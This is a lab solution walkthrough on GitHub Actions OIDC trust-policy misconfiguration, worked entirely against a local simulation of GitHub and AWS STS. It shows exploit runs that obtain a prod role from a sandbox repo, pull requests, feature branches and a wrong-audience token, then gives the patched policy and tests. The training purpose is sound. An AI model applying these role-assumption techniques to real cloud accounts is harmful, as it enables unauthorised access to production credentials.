# Solution — Lab 15b GitHub Actions OIDC → cloud role: the wildcard `sub` trap

> **Spoiler warning.** This shows which workflows get in, why, the patched trust policy, and a side-by-side comparison of seven candidate policies. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 30–45 minutes. **Where to run it:** any shell with Python 3 (stdlib only; Linux or macOS). No AWS or GitHub account is needed: `sim/oidc_sim.py` simulates GitHub's OIDC provider and AWS STS. All commands run from the lab directory:
> `cd modules/15-identity-at-scale/labs/oidc-trust-misconfig`
>
> Access key IDs in the output are random per run.

---

## 1. The bug in one paragraph

The `prod-deploy` role's trust policy (`vulnerable/trust_policy.json`, line 10) allows `sts:AssumeRoleWithWebIdentity` for any GitHub token whose `sub` matches `StringLike "repo:acme/*"`. That pattern was meant as "our org", but `sub` also encodes the **branch, PR or environment**, and `*` swallows all of it: every repo in the org (including a sandbox any member can create), every branch, every `pull_request` run, every tag. The policy also never pins `aud`, and the account's OIDC provider accepts two audiences, so a token minted for *another* relying party (`https://github.com/acme`) works too. None of the attacker's tokens is forged — GitHub really issued each one; the trust policy just failed to say *which* workflow it trusts. Fix: `StringEquals` on the exact `sub` (`repo:acme/api:ref:refs/heads/main`, or better an environment with required reviewers) and on `aud: sts.amazonaws.com`.

## 2. Background you need

- **The flow.** A job with `permissions: id-token: write` asks GitHub for a JWT with a chosen `aud`. GitHub signs it (RS256, keys at its JWKS URL) with claims it computes itself: `sub`, `repository`, `ref`, `environment`, `event_name`, `job_workflow_ref`, ... The job sends it to STS `AssumeRoleWithWebIdentity`.
- **What STS checks**, in order: signature against the registered OIDC provider for that `iss`; `exp`; `aud` ∈ the provider's **client ID list** (account-wide, shared by every role); then the **role's trust policy** conditions, with claims available as `token.actions.githubusercontent.com:<claim>`.
- **`sub` formats** (from `github_claims()` in the sim, matching GitHub's defaults):

```
 trigger                         sub
 ──────────────────────────────  ───────────────────────────────────────────
 job with environment: NAME      repo:ORG/REPO:environment:NAME
 pull_request event              repo:ORG/REPO:pull_request
 push / workflow_dispatch / ...  repo:ORG/REPO:ref:refs/heads/BRANCH
 tag push                        repo:ORG/REPO:ref:refs/tags/TAG
```

- **`StringLike`** supports `*` (any sequence, *including* `/` and `:`) and `?`. `StringEquals` is exact. The workflow can't choose its `sub`; it can only choose where it runs.

Module README: [§6.2 OIDC federation for CI (Lab 15b)](../../README.md#62-oidc-federation-for-ci-lab-15b), [§5 Workload identity](../../README.md#5-workload-identity-spiffespire-kubernetes-and-cloud-federation). Related: Lab 12.2 (Actions injection) and Lab 13c (the Terraform scanner flags this pattern).

## 3. Step-by-step walkthrough

### Step 1 — Look at the claims GitHub would issue

```bash
python3 -c "
import sys, json; sys.path.insert(0,'sim'); from oidc_sim import github_claims
for a in [('acme/api','refs/heads/main'), ('acme/api',None,'pull_request'), ('acme/api','refs/tags/v1.2.0'),
          ('acme/api','refs/heads/main','push','sts.amazonaws.com','production')]:
    print(json.dumps(github_claims(*a)))"
```

```
{"sub": "repo:acme/api:ref:refs/heads/main", "aud": "sts.amazonaws.com", "repository": "acme/api", "repository_owner": "acme", "ref": "refs/heads/main", "event_name": "push", "environment": "", "job_workflow_ref": "acme/api/.github/workflows/deploy.yml@refs/heads/main"}
{"sub": "repo:acme/api:pull_request", "aud": "sts.amazonaws.com", "repository": "acme/api", "repository_owner": "acme", "ref": "", "event_name": "pull_request", "environment": "", "job_workflow_ref": "acme/api/.github/workflows/deploy.yml@refs/pull/1/merge"}
{"sub": "repo:acme/api:ref:refs/tags/v1.2.0", "aud": "sts.amazonaws.com", "repository": "acme/api", "repository_owner": "acme", "ref": "refs/tags/v1.2.0", "event_name": "push", "environment": "", "job_workflow_ref": "acme/api/.github/workflows/deploy.yml@refs/tags/v1.2.0"}
{"sub": "repo:acme/api:environment:production", "aud": "sts.amazonaws.com", "repository": "acme/api", "repository_owner": "acme", "ref": "refs/heads/main", "event_name": "push", "environment": "production", "job_workflow_ref": "acme/api/.github/workflows/deploy.yml@refs/heads/main"}
```

Note the last one: when a job declares `environment: production`, `sub` becomes `...:environment:production` — the branch is **no longer in `sub`**, even though the job ran on `main`. That matters in Step 4.

### Step 2 — Run the exploit against the vulnerable policy

```bash
python3 exploit/assume_from_elsewhere.py vulnerable/trust_policy.json; echo "rc=$?"
```

```
[+] any other repo in the org (intern's sandbox)
      -> got ASIA1192A07C6C1C73A8 as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/intern-sandbox:ref:ref
[+] pull_request workflow in acme/api (PR from a fork)
      -> got ASIA96C5402BCE7B1E06 as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/api:pull_request
[+] unreviewed feature branch in acme/api
      -> got ASIA708CFBE1D511308D as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/api:ref:refs/heads/fea
[+] acme/api main, but a token minted for ANOTHER relying party (default aud https://github.com/acme)
      -> got ASIA6CA993269074148E as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/api:ref:refs/heads/mai
[-] token for an audience the provider never registered (Vault)
      -> InvalidIdentityToken: Incorrect token audience
[-] forged token from attacker's own IdP
      -> InvalidIdentityToken: no OIDC provider for issuer https://evil.example
EXPLOIT SUCCEEDED (4/6 untrusted workflows got prod credentials)
rc=0
```

(The session name is the first 32 characters of `sub`, which is why it's cut off.)

**Who could run each of these in a real org** (LAB.md Step 2):

| # | Attempt | Who can do it | Result |
|---|---|---|---|
| 1 | `acme/intern-sandbox` on main | Any org member allowed to create repos (often everyone), or anyone who compromises *any* org repo | **prod creds** |
| 2 | `pull_request` in `acme/api` | Anyone who can open a PR from a branch in the repo (and, if the workflow uses `pull_request_target` or the org allows fork PRs id-token access, outsiders) | **prod creds** |
| 3 | `feature/yolo` branch | Any developer with write access, without review | **prod creds** |
| 4 | main, `aud=https://github.com/acme` | Any step in the main workflow that requests a token for a different tool; or a token stolen from that other tool's logs | **prod creds** |
| 5 | `aud=https://vault.acme.internal` | — | STS rejects: audience not registered on the provider |
| 6 | Token from `https://evil.example` | — | STS rejects: no provider registered for that issuer |

Attempts 5 and 6 are the controls STS gives you for free. Attempts 1–4 are what the **trust policy** must stop.

### Step 3 — The patched policy

```bash
python3 exploit/assume_from_elsewhere.py patched/trust_policy.json; echo "rc=$?"
python3 exploit/assume_from_elsewhere.py patched/trust_policy.json --legit; echo "rc=$?"
```

```
[-] any other repo in the org (intern's sandbox)
      -> AccessDenied: Not authorized to perform sts:AssumeRoleWithWebIdentity
[-] pull_request workflow in acme/api (PR from a fork)
      -> AccessDenied: Not authorized to perform sts:AssumeRoleWithWebIdentity
[-] unreviewed feature branch in acme/api
      -> AccessDenied: Not authorized to perform sts:AssumeRoleWithWebIdentity
[-] acme/api main, but a token minted for ANOTHER relying party (default aud https://github.com/acme)
      -> AccessDenied: Not authorized to perform sts:AssumeRoleWithWebIdentity
[-] token for an audience the provider never registered (Vault)
      -> InvalidIdentityToken: Incorrect token audience
[-] forged token from attacker's own IdP
      -> InvalidIdentityToken: no OIDC provider for issuer https://evil.example
EXPLOIT FAILED
rc=1
[+] legit deploy workflow assumed role as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/api:ref:refs/heads/mai
rc=0
```

Attempts 1–3 fail the `sub` condition; attempt 4 has the right `sub` but fails the `aud` condition. The real deploy still works.

### Step 4 — Compare seven candidate policies

To see what each "looks safe" wildcard really allows, build several policies and try a set of genuine tokens against each. Put this in a temp dir:

```bash
T=$(mktemp -d)
cat > "$T/compare.py" <<'EOF'
import json, sys
sys.path.insert(0, "sim")
from oidc_sim import STSError, assume_role_with_web_identity, github_claims, mint

ROLE = "arn:aws:iam::111122223333:role/prod-deploy"
PROVIDER = "arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com"
H = "token.actions.githubusercontent.com"

def policy(cond):
    return {"Statement": [{"Effect": "Allow", "Principal": {"Federated": PROVIDER},
                           "Action": "sts:AssumeRoleWithWebIdentity", "Condition": cond}]}

POLICIES = {
    "no sub condition":         policy({}),
    "Like repo:acme*":          policy({"StringLike": {f"{H}:sub": "repo:acme*"}}),
    "Like repo:acme/*":         policy({"StringLike": {f"{H}:sub": "repo:acme/*"}}),
    "Like repo:acme/api:*":     policy({"StringLike": {f"{H}:sub": "repo:acme/api:*"}}),
    "Eq main, no aud":          policy({"StringEquals": {f"{H}:sub": "repo:acme/api:ref:refs/heads/main"}}),
    "Eq main + aud (patched)":  json.load(open("patched/trust_policy.json")),
    "Eq env:production + aud":  policy({"StringEquals": {f"{H}:aud": "sts.amazonaws.com",
                                                         f"{H}:sub": "repo:acme/api:environment:production"}}),
}
TOKENS = {
    "acme-evil/x main":        github_claims("acme-evil/x", "refs/heads/main"),
    "acme/intern-sandbox":     github_claims("acme/intern-sandbox", "refs/heads/main"),
    "acme/api PR":             github_claims("acme/api", event="pull_request"),
    "acme/api feature/yolo":   github_claims("acme/api", "refs/heads/feature/yolo"),
    "acme/api tag v1.2.0":     github_claims("acme/api", "refs/tags/v1.2.0"),
    "acme/api main aud=gh":    github_claims("acme/api", "refs/heads/main", aud="https://github.com/acme"),
    "acme/api main (legit)":   github_claims("acme/api", "refs/heads/main"),
    "acme/api env:production": github_claims("acme/api", "refs/heads/main", environment="production"),
}
names = list(POLICIES)
print(f"{'token':26}" + "".join(f"{i+1:>3}" for i in range(len(names))))
for tname, claims in TOKENS.items():
    row = []
    for p in names:
        try:
            assume_role_with_web_identity(mint(claims), ROLE, POLICIES[p], PROVIDER); row.append("Y")
        except STSError:
            row.append(".")
    print(f"{tname:26}" + "".join(f"{c:>3}" for c in row))
print()
for i, n in enumerate(names, 1):
    print(f"{i} = {n}")
EOF
python3 "$T/compare.py"
```

```
token                       1  2  3  4  5  6  7
acme-evil/x main            Y  Y  .  .  .  .  .
acme/intern-sandbox         Y  Y  Y  .  .  .  .
acme/api PR                 Y  Y  Y  Y  .  .  .
acme/api feature/yolo       Y  Y  Y  Y  .  .  .
acme/api tag v1.2.0         Y  Y  Y  Y  .  .  .
acme/api main aud=gh        Y  Y  Y  Y  Y  .  .
acme/api main (legit)       Y  Y  Y  Y  Y  Y  .
acme/api env:production     Y  Y  Y  Y  .  .  Y

1 = no sub condition
2 = Like repo:acme*
3 = Like repo:acme/*
4 = Like repo:acme/api:*
5 = Eq main, no aud
6 = Eq main + aud (patched)
7 = Eq env:production + aud
```

How to read it (Y = gets prod credentials):

- **1, no `sub`:** every repo on GitHub, including a stranger's (`acme-evil/x`).
- **2, `repo:acme*`:** missing slash — `acme-evil` is a *different org* anyone can register.
- **3, `repo:acme/*` (the lab's bug):** every repo, branch, PR and tag in the org.
- **4, `repo:acme/api:*`:** right repo, but every branch, PR and tag.
- **5, exact `sub`, no `aud`:** only `main`, but the token for another relying party still gets in.
- **6, patched:** only the real deploy.
- **7, environment:** only jobs that run in the `production` environment — and the legit *push-on-main* token is **not** accepted, because a job in an environment gets a different `sub`. Policies 6 and 7 are mutually exclusive: pick the one that matches how your workflow is written.

### Step 5 — Branch pin vs environment pin (LAB.md Step 3)

| | `ref:refs/heads/main` | `environment:production` |
|---|---|---|
| Who can get credentials | Anyone who can make a workflow run on `main` (push, merge, or edit `.github/workflows/` on main) | Only jobs that GitHub lets into the `production` environment |
| Extra gates GitHub enforces | Branch protection (if configured) | **Required reviewers** (a human approves each deploy), wait timers, **deployment branch rules** (e.g. only `main`), environment-scoped secrets |
| Failure mode | A merged-but-malicious workflow step on main deploys immediately | Without a deployment-branch rule, a feature branch could request the environment; reviewers still have to approve |

The **environment pin is stronger**, *if* the environment has required reviewers and a deployment-branch rule limiting it to `main`. It adds a human approval at deploy time that a branch pin can't express. Stronger still: customise the org's `sub` template to include `job_workflow_ref`, so only one central, reviewed reusable workflow can deploy.

## 4. The exploit, explained line by line

```python
ATTEMPTS = [
    ("any other repo in the org (intern's sandbox)",
     mint(github_claims("acme/intern-sandbox", "refs/heads/main"))),
```
`mint()` is the simulated **GitHub** signer, using GitHub's real key (`IDP_KEYS[GITHUB_ISS]`). The attacker forges nothing — this is the token GitHub would issue to a workflow in that repo.

```python
    ("acme/api main, but a token minted for ANOTHER relying party (default aud https://github.com/acme)",
     mint(github_claims("acme/api", "refs/heads/main", aud="https://github.com/acme"))),
```
Same repo and branch as the real deploy, different audience. `PROVIDER_CLIENT_IDS` in the sim registers both `sts.amazonaws.com` and `https://github.com/acme`, so STS's account-wide audience check passes.

```python
    ("forged token from attacker's own IdP",
     mint(github_claims("acme/api", "refs/heads/main"), iss="https://evil.example", key=b"k" * 32)),
```
The control case: claims can say anything, but STS only trusts registered issuers and their keys.

In the STS simulation (`sim/oidc_sim.py`):

```python
key = IDP_KEYS.get(iss)                       # 1. known issuer?
if not hmac.compare_digest(...): ...          #    signature valid?
if time.time() > claims.get("exp", 0): ...    #    not expired?
if claims.get("aud") not in PROVIDER_CLIENT_IDS.get(iss, set()): ...   # aud registered on provider?
ctx = {f"{host}:{k}": v for k, v in claims.items() if isinstance(v, str)}
for op, kv in (st.get("Condition") or {}).items():
    for k, v in kv.items():
        ok &= _cond_ok(op, ctx.get(k), v if isinstance(v, list) else [v])   # 2. trust policy
```
Claims become condition keys such as `token.actions.githubusercontent.com:sub`. `StringLike` is `fnmatch.fnmatchcase`, where `*` matches any characters including `/` and `:`, just like IAM. With no `Condition` at all, `ok` stays `True` — policy 1 in Step 4.

## 5. The fix, explained

```diff
-      "Sid": "GitHubActionsDeploy",
+      "Sid": "GitHubActionsDeployFromApiMainOnly",
       ...
       "Condition": {
-        "StringLike": { "token.actions.githubusercontent.com:sub": "repo:acme/*" }
+        "StringEquals": {
+          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
+          "token.actions.githubusercontent.com:sub": "repo:acme/api:ref:refs/heads/main"
+        }
       }
```

| Change | Stops | Why |
|---|---|---|
| `StringLike` → `StringEquals` | Wildcard over-match | No pattern semantics; the string must be exactly this. |
| `sub` = `repo:acme/api:ref:refs/heads/main` | Other repos, branches, PRs, tags (attempts 1–3) | GitHub computes `sub` from where the job runs; a workflow can't pick it. |
| `aud` = `sts.amazonaws.com` | Tokens for other relying parties (attempt 4) | The provider's client-ID list is account-wide; the role pins its own contract. |

Both keys are inside one `StringEquals` block, so both must match (AND).

**What it does NOT cover:**

- Anyone who can **get code to run on `main`** of `acme/api` can deploy: protect with branch protection, required reviews, CODEOWNERS on `.github/workflows/`, and ideally the environment pin with reviewers.
- A **compromised third-party Action** inside the legit workflow runs *as* that workflow (e.g. the 2025 `tj-actions/changed-files` compromise). Pin Actions by commit SHA (Lab 12.2).
- **Token/credential theft** within the run: short session duration, minimal role permissions (Lab 13c), runner egress controls.
- The role's **permission policy**: the trust policy decides who; the permission policy decides what.

### A trap with negated operators: missing claims

The patched policy uses only positive operators (`StringEquals`), which never match a key that isn't in the token. Negated operators behave the other way. In IAM, when the condition key is **absent** from the request:

| Operator | Key absent → |
|---|---|
| `StringEquals`, `StringLike` | **false** (nothing to match) |
| `StringNotEquals`, `StringNotLike` | **true** (a missing value is "not equal to" anything) |
| any `...IfExists` variant | **true** ("if it exists, check it; otherwise ignore") |

So a "deny-list" trust condition such as `"StringNotEquals": {"token.actions.githubusercontent.com:deployment_tier": "sandbox"}` admits every token that simply **doesn't carry** that claim. `_cond_ok()` in `sim/oidc_sim.py` implements this table:

```python
base = op.removesuffix("IfExists")
if base not in SUPPORTED_OPS:
    raise STSError(f"unsupported operator {op}")
if ctx_val is None:
    return op.endswith("IfExists") or base in NEGATED_OPS
```

`sim/test_oidc_sim.py` checks each row, plus an end-to-end case: a token from `acme/intern-sandbox` with no `deployment_tier` claim gets credentials from a policy whose only condition is that `StringNotEquals`. `test.sh` runs it first:

```bash
python3 -B sim/test_oidc_sim.py
```

```
test_missing_claim_passes_negated_condition (__main__.EndToEnd.test_missing_claim_passes_negated_condition) ... ok
test_present_claim_is_evaluated (__main__.EndToEnd.test_present_claim_is_evaluated) ... ok
test_ifexists_always_matches (__main__.MissingKey.test_ifexists_always_matches) ... ok
test_negated_operators_match (__main__.MissingKey.test_negated_operators_match) ... ok
test_positive_operators_do_not_match (__main__.MissingKey.test_positive_operators_do_not_match) ... ok
test_unsupported_operator_is_an_error (__main__.PresentKey.test_unsupported_operator_is_an_error) ... ok
test_values (__main__.PresentKey.test_values) ... ok

----------------------------------------------------------------------
Ran 7 tests in 0.001s

OK
```

The lesson for real policies: build trust conditions from **positive** matches on claims GitHub always sets (`sub`, `aud`). If you must use a negated operator, pair it with a positive match, or with a `"Null": {"<key>": "false"}` condition that requires the key to be present (the sim doesn't model `Null`).

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== STS simulation unit checks (condition operators, IAM missing-key semantics)
Ran 7 tests in 0.001s

OK
== vulnerable trust policy
[+] any other repo in the org (intern's sandbox)
      -> got ASIA... as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/intern-sandbox:ref:ref
...
EXPLOIT SUCCEEDED (4/6 untrusted workflows got prod credentials)
== patched trust policy
[-] any other repo in the org (intern's sandbox)
      -> AccessDenied: Not authorized to perform sts:AssumeRoleWithWebIdentity
...
[-] forged token from attacker's own IdP
      -> InvalidIdentityToken: no OIDC provider for issuer https://evil.example
EXPLOIT FAILED
[+] legit deploy workflow assumed role as arn:aws:sts::111122223333:assumed-role/prod-deploy/repo:acme/api:ref:refs/heads/mai
PASS
rc=0
```

Four checks: the simulation's unit checks pass, the exploit wins against `vulnerable/`, loses against `patched/`, and `--legit` (a genuine `acme/api` main token with `aud=sts.amazonaws.com`) still works against `patched/`.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| Your policy blocks everything, including `--legit` | Typo in `sub` (e.g. `refs/heads/main` missing, `repo:acme/api:main`) | Copy the exact format from Step 1 |
| `--legit` fails after you switch to the environment pin | The legit token in the exploit has no environment, so its `sub` is `...:ref:refs/heads/main` | That's expected (Step 4, column 7); in real life the deploy job must declare `environment: production` |
| A policy with only `StringNotEquals`/`StringNotLike` lets in tokens you meant to block | The token doesn't carry that claim, and negated operators match a missing key | Use positive matches on `sub`/`aud`; add a `Null: false` check for keys you negate |
| Feature branch still gets in | You kept `StringLike` with `repo:acme/api:*` | Use `StringEquals` and the full `sub` |
| Attempt 4 still succeeds | You pinned `sub` but not `aud` | Add `"...:aud": "sts.amazonaws.com"` in the same `StringEquals` block |
| `AccessDenied` for a policy that looks right | `Principal.Federated` ARN or `Action` differs from what the exploit passes | Keep `arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com` and `sts:AssumeRoleWithWebIdentity` |
| `json.decoder.JSONDecodeError` | Trailing comma or comments in your JSON | IAM policies are strict JSON: no comments, no trailing commas |

## 8. Check your understanding

<details><summary>1. Why is <code>repo:acme/*</code> not "only our org's repos on main"?</summary>

`sub` encodes the repo **and** the branch/PR/environment/tag, and `StringLike`'s `*` matches any characters, including `/` and `:`. So it matches every repo in the org and every trigger in each repo, including PRs and unreviewed branches.
</details>

<details><summary>2. What's wrong with <code>repo:acme*</code>?</summary>

No slash after the org name, so it also matches `repo:acme-evil/...` — a different GitHub org that anyone can create.
</details>

<details><summary>3. STS already checks <code>aud</code>. Why pin it again in the trust policy?</summary>

STS checks `aud` against the OIDC provider's client-ID list, which is account-wide and can contain several audiences. Pinning it in the role means only tokens minted specifically for STS work for this role, not tokens meant for some other tool that happens to be registered.
</details>

<details><summary>4. Can an attacker who controls a workflow file choose the <code>sub</code> claim?</summary>

No. GitHub computes `sub` from the repo, ref, event and environment of the job. The attacker can only choose *where* their workflow runs, which is why the policy must exclude every place except the deploy job.
</details>

<details><summary>5. You switch the deploy job to <code>environment: production</code>, and deploys start failing with AccessDenied. Why, and what's the right policy now?</summary>

A job in an environment gets `sub = repo:acme/api:environment:production`, not `...:ref:refs/heads/main`. Update the trust policy to that `sub` (plus `aud`), and configure required reviewers and a deployment-branch rule (`main` only) on the GitHub environment.
</details>
